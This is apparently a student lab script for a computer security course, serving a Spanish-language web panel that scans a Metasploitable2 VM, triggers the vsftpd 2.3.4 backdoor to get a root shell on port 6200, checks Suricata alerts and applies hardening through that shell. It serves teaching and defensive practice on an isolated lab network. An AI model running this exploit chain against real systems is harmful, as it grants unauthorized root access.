#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Panel web de demostracion en vivo - Computer Security 6CV1 - Equipo 2.
Uso (en Kali):   sudo python3 demo_web.py
Luego abre en el navegador de Kali:  http://localhost:8080
Solo contra la VM Metasploitable2 del laboratorio propio y autorizado.
"""
import http.server, subprocess, urllib.parse, os, time

# ------------------------- CONFIGURACION -------------------------
V    = "192.168.56.101"          # Metasploitable2 (victima)
IF   = "eth0"                    # interfaz de Kali
RED  = "192.168.56.0/24"         # red aislada
KALI = "192.168.56.102"          # Kali (atacante)
FL   = "/var/log/suricata/fast.log"
YAML = "/etc/suricata/suricata.yaml"
NP   = "Fase3-IPN-2026-Seg"      # credencial rotada en el endurecimiento
PORT = 8080
# -----------------------------------------------------------------

def run_full(cmd, t=200):
    try:
        return subprocess.run(cmd, shell=True, timeout=t, stdout=subprocess.PIPE,
                              stderr=subprocess.STDOUT, text=True).stdout
    except Exception as e:
        return f"[error:{e}]"

def live(cmd, buf=None, t=200):
    """Ejecuta y va entregando la salida linea por linea (en vivo)."""
    try:
        p = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE,
                             stderr=subprocess.STDOUT, text=True, bufsize=1)
    except Exception as e:
        yield "RAW|[error:" + str(e) + "]"; return
    start = time.time()
    for line in iter(p.stdout.readline, ''):
        if buf is not None: buf.append(line)
        yield "RAW|" + line.rstrip("\n")
        if time.time() - start > t:
            p.kill(); yield "RAW|[tiempo agotado]"; break
    p.wait()

def trig():
    run_full(f"printf 'USER x:)\\r\\nPASS x\\r\\n' | nc -w 3 {V} 21", 12)

# ----------------------------- ACCIONES (generadores) -----------------------------
def a_verificar():
    yield "HDR|VERIFICAR ENTORNO"
    yield "STEP|Direccion IP de Kali"
    yield from live(f"ip -4 addr show {IF} | grep inet")
    yield f"STEP|Probando conectividad con la victima {V} ..."
    buf = []; yield from live(f"ping -c 2 -W 2 {V}", buf, 12)
    out = "".join(buf)
    if "0% packet loss" in out: yield "OK|Victima accesible en la red aislada."
    else: yield "BAD|La victima NO responde (revisa que este encendida)."

def a_recon():
    yield "HDR|FASE 1 · RECONOCIMIENTO"
    yield f"STEP|Descubriendo hosts activos en {RED} ..."
    yield from live(f"nmap -sn {RED}", None, 90)
    yield f"STEP|Escaneando servicios y versiones de {V} (puede tardar) ..."
    buf = []; yield from live(f"nmap -sS -sV {V}", buf, 200)
    if "vsftpd 2.3.4" in "".join(buf):
        yield "BOX|y|HALLAZGO: vsftpd 2.3.4  ->  CVE-2011-2523 (CVSS 9.8)"

def a_exploit():
    yield "HDR|FASE 1 · EXPLOTAR vsFTPd  ->  ROOT"
    yield "STEP|Disparando el backdoor (usuario con ':)') en el puerto 21 ..."
    trig()
    yield "STEP|Conectando a la shell de root en el puerto 6200 ..."
    buf = []; yield from live(f"printf 'id\\nuname -a\\nwhoami\\n' | nc -w 4 {V} 6200", buf, 14)
    out = "".join(buf)
    if "uid=0(root)" in out:
        yield "BOX|r|ROOT OBTENIDO  ·  uid=0  ·  control total del sistema"
    else:
        yield "WARN|Sin shell. Si la victima esta endurecida, reiniciala (boton Restaurar)."

def a_suricata():
    yield "HDR|FASE 2 · ESTADO DEL IDS (Suricata)"
    pid = run_full("pidof suricata").strip()
    if pid:
        yield f"OK|Suricata esta corriendo (PID {pid})."
    else:
        yield "WARN|Suricata NO estaba corriendo. Arrancandolo ..."
        run_full("rm -f /var/run/suricata.pid")
        run_full(f"suricata -i {IF} -c {YAML} -D", 25); time.sleep(18)
        p = run_full("pidof suricata").strip()
        (yield f"OK|Suricata arrancado (PID {p}).") if p else (yield "BAD|No se pudo arrancar Suricata.")
    r = run_full("grep -E 'rule files processed' /var/log/suricata/suricata.log | tail -1")
    if r.strip(): yield "STEP|Reglas cargadas:"; yield "RAW|" + r.strip()

def a_detectar():
    yield "HDR|FASE 2 · ATAQUE + DETECCION"
    run_full(f"rm -f {FL}")
    yield "STEP|Lanzando la cadena de ataque (escaneo + backdoor + shell) ..."
    yield from live(f"nmap -sS -p 1-1000 --min-rate 3000 -n {V}", None, 90)
    trig(); run_full(f"printf 'id\\n' | nc -w 3 {V} 6200", 8); time.sleep(3)
    yield "STEP|Alertas registradas por Suricata (fast.log):"
    alerts = run_full(f"grep -iE 'LAB |nmap|vsftpd|root' {FL} | sort -u | head -15")
    for ln in (alerts or "(sin alertas)").splitlines(): yield "RAW|" + ln
    for sid, d in [("1000001","Backdoor vsFTPd (pto 21)"),
                   ("1000002","Shell root (pto 6200)"),
                   ("1000003","Escaneo Nmap SYN")]:
        n = run_full(f"grep -c {sid} {FL}").strip() or "0"
        yield f"OK|SID {sid}  [{d}]  ->  {n} alerta(s)"

def a_endurecer():
    yield "HDR|FASE 3 · ENDURECIMIENTO (Protect)"
    yield "STEP|Rotando credenciales + firewall 21/6200 + deteniendo vsFTPd ..."
    trig()
    p = ('nohup sh -c "sleep 4; iptables -A INPUT -p tcp --dport 6200 -j DROP" >/dev/null 2>&1 & '
         f'echo "msfadmin:{NP}" | chpasswd; echo CREDS_ROTADAS; '
         'iptables -A INPUT -p tcp --dport 21 -j DROP; echo FW21_OK; '
         'iptables -L INPUT -n | grep -i drop; killall vsftpd; echo VSFTPD_OFF')
    buf = []; yield from live(f"printf '{p}\\n' | nc -w 5 {V} 6200", buf, 15)
    out = "".join(buf); time.sleep(6)
    if "CREDS_ROTADAS" in out: yield "OK|Credenciales por defecto rotadas"
    if "FW21_OK" in out: yield "OK|Firewall aplicado (DROP en 21 y 6200)"
    if "VSFTPD_OFF" in out: yield "OK|Servicio vsFTPd detenido"
    yield "BOX|g|ENDURECIMIENTO APLICADO  ·  R-01 en mitigacion"

def a_bloqueo():
    yield "HDR|FASE 3 · VERIFICAR BLOQUEO"
    yield "STEP|Escaneando los puertos del ataque ..."
    yield from live(f"nmap -p 21,6200 -Pn --max-retries 1 {V}", None, 50)
    yield "STEP|Intentando re-explotar el backdoor ..."
    trig(); buf = []; yield from live(f"printf 'id\\n' | nc -w 5 {V} 6200", buf, 12)
    if "uid=" in "".join(buf):
        yield "WARN|Aun responde: la victima no esta del todo endurecida."
    else:
        yield "BOX|g|ATAQUE BLOQUEADO  ·  sin shell, sin acceso root"

def a_reset():
    yield "HDR|RESTAURAR VICTIMA (repetir la demo)"
    yield "STEP|Las reglas de iptables NO son persistentes en Metasploitable2."
    yield "RAW|Para dejar la victima VULNERABLE otra vez:"
    yield "RAW|  A) En VirtualBox: clic derecho en Metasploitable2 > Reiniciar."
    yield "RAW|     Al bootear, el firewall se limpia y vsFTPd arranca solo."
    yield "RAW|  B) O restaura el snapshot 'Vulnerable'."
    yield "OK|Luego usa 'Verificar entorno' y empieza por la Fase 1."

ACTIONS = {"verificar":a_verificar, "recon":a_recon, "exploit":a_exploit,
           "suricata":a_suricata, "detectar":a_detectar, "endurecer":a_endurecer,
           "bloqueo":a_bloqueo, "reset":a_reset}

PAGE = r"""<!DOCTYPE html><html lang="es"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Demo Computer Security 6CV1 - Equipo 2</title>
<style>
:root{--bg:#0b1020;--pan:#141b2e;--pan2:#1b2540;--tx:#e6ecf5;--dim:#9fb0cc;--ln:#263253;--ac:#38bdf8}
*{box-sizing:border-box}html,body{margin:0;height:100%}
body{background:linear-gradient(180deg,#0b1020,#0d1326);color:var(--tx);
font-family:-apple-system,Segoe UI,Roboto,Arial,sans-serif;display:flex;flex-direction:column;height:100vh}
header{padding:14px 18px;border-bottom:1px solid var(--ln);background:rgba(11,16,32,.9)}
header h1{margin:0;font-size:17px}
header .sub{color:var(--dim);font-size:12.5px;margin-top:2px}
.chips{display:flex;gap:7px;flex-wrap:wrap;margin-top:8px}
.chip{background:var(--pan2);border:1px solid var(--ln);border-radius:20px;padding:3px 10px;font-size:11.5px;color:var(--dim)}
.main{flex:1;display:flex;min-height:0}
.side{width:320px;overflow-y:auto;padding:14px;border-right:1px solid var(--ln)}
.grp{margin-bottom:16px}
.grp h3{margin:0 0 8px;font-size:12px;letter-spacing:.5px;text-transform:uppercase}
.btn{display:block;width:100%;text-align:left;margin:6px 0;padding:10px 12px;border-radius:10px;
border:1px solid var(--ln);background:var(--pan);color:var(--tx);font-size:13.5px;cursor:pointer;transition:.15s}
.btn:hover:not(:disabled){border-color:var(--ac);transform:translateX(2px)}
.btn:disabled{opacity:.45;cursor:not-allowed}
.btn b{display:inline-block;width:22px;color:var(--ac)}
.r .btn b{color:#f87171}.b .btn b{color:#60a5fa}.g .btn b{color:#4ade80}.y .btn b{color:#fbbf24}
.con{flex:1;display:flex;flex-direction:column;min-width:0}
.con .bar{padding:8px 14px;border-bottom:1px solid var(--ln);display:flex;align-items:center;gap:10px;font-size:12.5px;color:var(--dim)}
.dot{width:9px;height:9px;border-radius:50%;background:#4ade80}
.dot.run{background:#fbbf24;animation:pulse 1s infinite}
@keyframes pulse{50%{opacity:.3}}
.out{flex:1;overflow-y:auto;padding:14px 16px;font-family:Consolas,Menlo,monospace;font-size:13px;line-height:1.5}
.clr{margin-left:auto;background:var(--pan2);border:1px solid var(--ln);color:var(--tx);border-radius:7px;padding:4px 10px;font-size:12px;cursor:pointer}
.hdr{color:#38bdf8;font-weight:700;margin:14px 0 6px;border-bottom:1px solid var(--ln);padding-bottom:4px}
.step{color:var(--dim)}.step:before{content:"▸ ";color:#64748b}
.ok{color:#4ade80}.ok:before{content:"✓ "}
.bad{color:#f87171}.bad:before{content:"✗ "}
.warn{color:#fbbf24}.warn:before{content:"! "}
.raw{color:#9fb0cc;white-space:pre-wrap}
.box{margin:12px 0;padding:11px 14px;border-radius:10px;font-weight:700;display:inline-block}
.box.r{background:rgba(248,113,113,.12);border:1px solid #f87171;color:#fca5a5}
.box.g{background:rgba(74,222,128,.12);border:1px solid #4ade80;color:#86efac}
.box.y{background:rgba(251,191,36,.12);border:1px solid #fbbf24;color:#fcd34d}
.hint{color:#64748b;font-style:italic}
</style></head><body>
<header>
  <h1>🛡️ Panel de demostracion — Computer Security 6CV1 · Equipo 2</h1>
  <div class="sub">Ciclo Rojo → Azul → Endurecimiento sobre laboratorio autorizado</div>
  <div class="chips"><span class="chip">Atacante: KALIIP</span><span class="chip">Victima: VICIP</span><span class="chip">Red: REDIP</span></div>
</header>
<div class="main">
  <div class="side">
    <div class="grp"><h3 style="color:#38bdf8">Preparacion</h3>
      <button class="btn" data-a="verificar"><b>0</b>Verificar entorno</button></div>
    <div class="grp r"><h3 style="color:#f87171">Fase 1 · Ataque (Rojo)</h3>
      <button class="btn" data-a="recon"><b>1</b>Reconocimiento (nmap)</button>
      <button class="btn" data-a="exploit"><b>2</b>Explotar vsFTPd → root</button></div>
    <div class="grp b"><h3 style="color:#60a5fa">Fase 2 · Deteccion (Azul)</h3>
      <button class="btn" data-a="suricata"><b>3</b>Estado de Suricata</button>
      <button class="btn" data-a="detectar"><b>4</b>Lanzar ataque y ver alertas</button></div>
    <div class="grp g"><h3 style="color:#4ade80">Fase 3 · Endurecimiento</h3>
      <button class="btn" data-a="endurecer"><b>5</b>Aplicar endurecimiento</button>
      <button class="btn" data-a="bloqueo"><b>6</b>Verificar bloqueo</button></div>
    <div class="grp y"><h3 style="color:#fbbf24">Utilidades</h3>
      <button class="btn" data-a="reset"><b>R</b>Restaurar victima</button></div>
  </div>
  <div class="con">
    <div class="bar"><span class="dot" id="dot"></span><span id="st">Listo. Elige una accion.</span>
      <button class="clr" onclick="document.getElementById('out').innerHTML='';setIdle()">Limpiar consola</button></div>
    <div class="out" id="out"><div class="hint">La salida de cada accion aparecera aqui en vivo. Ejecuta con privilegios (sudo) para que los escaneos SYN funcionen.</div></div>
  </div>
</div>
<script>
const out=document.getElementById('out'), dot=document.getElementById('dot'), st=document.getElementById('st');
let busy=false;
function add(cls,txt){const d=document.createElement('div');d.className=cls;d.textContent=txt;out.appendChild(d);out.scrollTop=out.scrollHeight;}
function setIdle(){busy=false;dot.classList.remove('run');st.textContent='Listo. Elige una accion.';document.querySelectorAll('.btn').forEach(b=>b.disabled=false);}
function render(line){const i=line.indexOf('|');const t=i<0?'RAW':line.slice(0,i);const r=i<0?line:line.slice(i+1);
  if(t==='HDR')add('hdr',r);else if(t==='STEP')add('step',r);else if(t==='OK')add('ok',r);
  else if(t==='BAD')add('bad',r);else if(t==='WARN')add('warn',r);
  else if(t==='BOX'){const j=r.indexOf('|');const c=r.slice(0,j);const m=r.slice(j+1);const d=document.createElement('div');d.className='box '+c;d.textContent=m;out.appendChild(d);out.scrollTop=out.scrollHeight;}
  else add('raw',r);}
async function runAction(a){
  if(busy)return;busy=true;dot.classList.add('run');document.querySelectorAll('.btn').forEach(b=>b.disabled=true);
  st.textContent='Ejecutando: '+a+' ...';
  try{
    const resp=await fetch('/stream?a='+encodeURIComponent(a));
    const rd=resp.body.getReader();const dec=new TextDecoder();let buf='';
    while(true){const {done,value}=await rd.read();if(done)break;
      buf+=dec.decode(value,{stream:true});let nl;
      while((nl=buf.indexOf('\n'))>=0){const ln=buf.slice(0,nl);buf=buf.slice(nl+1);if(ln.length)render(ln);}}
    if(buf.length)render(buf);
  }catch(e){add('bad','Error de conexion: '+e);}
  setIdle();
}
document.querySelectorAll('.btn').forEach(b=>b.addEventListener('click',()=>runAction(b.dataset.a)));
</script></body></html>"""
PAGE = PAGE.replace("KALIIP", KALI + " (Kali)").replace("VICIP", V + " (Metasploitable2)").replace("REDIP", RED)

class H(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        if u.path == "/":
            body = PAGE.encode("utf-8")
            self.send_response(200); self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body))); self.end_headers(); self.wfile.write(body)
        elif u.path == "/stream":
            a = urllib.parse.parse_qs(u.query).get("a", [""])[0]
            self.send_response(200); self.send_header("Content-Type", "text/plain; charset=utf-8")
            self.send_header("Cache-Control", "no-cache"); self.end_headers()
            gen = ACTIONS.get(a)
            try:
                if gen:
                    for line in gen():
                        self.wfile.write((line + "\n").encode("utf-8")); self.wfile.flush()
                else:
                    self.wfile.write(b"BAD|accion desconocida\n")
            except (BrokenPipeError, ConnectionResetError):
                pass
        else:
            self.send_response(404); self.end_headers()

def main():
    try:
        srv = http.server.ThreadingHTTPServer(("0.0.0.0", PORT), H)
    except OSError as e:
        print(f"No se pudo abrir el puerto {PORT}: {e}"); return
    print("="*56)
    print("  Panel de demo Computer Security 6CV1 - Equipo 2")
    print("="*56)
    print(f"  Abre en el navegador de Kali:  http://localhost:{PORT}")
    print(f"  (o desde el anfitrion:         http://{KALI}:{PORT} )")
    print("  Ejecuta con sudo para los escaneos SYN.  Ctrl+C para salir.")
    print("="*56)
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        print("\n  Saliendo...")

if __name__ == "__main__":
    main()
